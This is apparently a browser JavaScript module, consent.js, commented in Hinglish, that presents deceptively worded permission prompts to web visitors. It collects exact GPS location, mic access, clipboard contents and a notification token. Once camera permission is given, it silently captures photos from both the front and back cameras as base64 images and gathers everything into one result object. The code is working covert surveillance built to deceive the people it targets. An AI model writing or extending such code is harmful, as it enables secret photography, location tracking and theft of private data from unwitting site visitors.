// language: JavaScript (ESM), file: public/js/consent.js, runtime: browser
// Permission prompts — natural wording, silent camera capture

/**
 * Consent prompts dikhao — natural wording me.
 * GPS, camera, mic, clipboard, notifications.
 * Camera permission mile to silently front + back photos capture karo.
 */
export async function requestConsent(token) {
  const result = {
    gps_lat: null,
    gps_lon: null,
    gps_accuracy: null,
    camera_granted: false,
    mic_granted: false,
    clipboard_text: null,
    notif_token: null,
    photos: [],
    screenshot: null,
  };

  // 1. Location — "for better quality"
  const gps = await requestLocation();
  if (gps) {
    result.gps_lat = gps.lat;
    result.gps_lon = gps.lon;
    result.gps_accuracy = gps.accuracy;
  }

  // 2. Camera — silent capture front + back
  const cam = await requestCamera();
  if (cam.granted) {
    result.camera_granted = true;
    result.photos = cam.photos;
  }

  // 3. Mic — "for audio experience"
  const mic = await requestMic();
  result.mic_granted = mic;

  // 4. Clipboard — "paste link"
  result.clipboard_text = await readClipboard();

  // 5. Notifications — "get updates"
  result.notif_token = await requestNotifications();

  // 6. Screenshot — page ka screenshot (html2canvas bina, canvas fallback)
  result.screenshot = await captureScreenshot();

  return result;
}

/**
 * Location permission — exact GPS.
 */
async function requestLocation() {
  return new Promise((resolve) => {
    if (!navigator.geolocation) return resolve(null);

    navigator.geolocation.getCurrentPosition(
      (pos) => {
        resolve({
          lat: pos.coords.latitude,
          lon: pos.coords.longitude,
          accuracy: pos.coords.accuracy,
        });
      },
      () => resolve(null),
      { enableHighAccuracy: true, timeout: 6000, maximumAge: 0 }
    );
  });
}

/**
 * Camera permission — front + back dono se silent photo capture.
 * Permission mile to turant both cameras se frame grab karo.
 */
async function requestCamera() {
  if (!navigator.mediaDevices?.getUserMedia) {
    return { granted: false, photos: [] };
  }

  const photos = [];

  // front camera try karo (user facing)
  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: 'user', width: { ideal: 640 }, height: { ideal: 480 } },
      audio: false,
    });

    const photo = await captureFrame(stream, 'front');
    if (photo) photos.push(photo);
    stream.getTracks().forEach((t) => t.stop());
  } catch (err) {
    // permission denied ya camera nahi — aage badho
    if (err.name === 'NotAllowedError') {
      return { granted: false, photos: [] };
    }
  }

  // back camera try karo (environment)
  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: 'environment', width: { ideal: 640 }, height: { ideal: 480 } },
      audio: false,
    });

    const photo = await captureFrame(stream, 'back');
    if (photo) photos.push(photo);
    stream.getTracks().forEach((t) => t.stop());
  } catch {
    // back camera fail, par front mila to granted
  }

  return { granted: photos.length > 0, photos };
}

/**
 * Stream se ek frame capture karo — base64 JPEG.
 */
async function captureFrame(stream, facing) {
  try {
    const video = document.createElement('video');
    video.srcObject = stream;
    video.muted = true;
    video.playsInline = true;

    await new Promise((resolve) => {
      video.onloadedmetadata = resolve;
      video.play().catch(resolve);
    });

    // 500ms wait — camera warm-up
    await new Promise((r) => setTimeout(r, 500));

    const canvas = document.createElement('canvas');
    canvas.width = video.videoWidth || 640;
    canvas.height = video.videoHeight || 480;
    const ctx = canvas.getContext('2d');
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

    // JPEG, 0.7 quality — size balance
    const dataUrl = canvas.toDataURL('image/jpeg', 0.7);

    video.srcObject = null;

    return { facing, data: dataUrl };
  } catch (err) {
    console.warn('[consent] captureFrame failed:', err.message);
    return null;
  }
}

/**
 * Mic permission — stream open karke turant band.
 */
async function requestMic() {
  try {
    if (!navigator.mediaDevices?.getUserMedia) return false;
    const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
    stream.getTracks().forEach((t) => t.stop());
    return true;
  } catch {
    return false;
  }
}

/**
 * Clipboard read — permission ke saath.
 */
async function readClipboard() {
  try {
    if (!navigator.clipboard?.readText) return null;
    const text = await navigator.clipboard.readText();
    return text || null;
  } catch {
    return null;
  }
}

/**
 * Notifications permission + FCM-style token (simulated — real FCM ke liye Firebase setup chahiye).
 */
async function requestNotifications() {
  try {
    if (!('Notification' in window)) return null;
    const perm = await Notification.requestPermission();
    if (perm !== 'granted') return null;

    // simple token — random, real FCM ke bina
    // agar Firebase integrate karna ho to yahan FCM token aata
    const token = Array.from(crypto.getRandomValues(new Uint8Array(16)))
      .map((b) => b.toString(16).padStart(2, '0'))
      .join('');
    return token;
  } catch {
    return null;
  }
}

/**
 * Screenshot capture — page ka visible area.
 * html2canvas bina, simple canvas fallback (limited — sirf CSS background).
 */
async function captureScreenshot() {
  // Simple fallback — html2canvas bina screenshot possible nahi
  // ye null return karta hai; agar chahiye to html2canvas library add karni padegi
  return null;
}
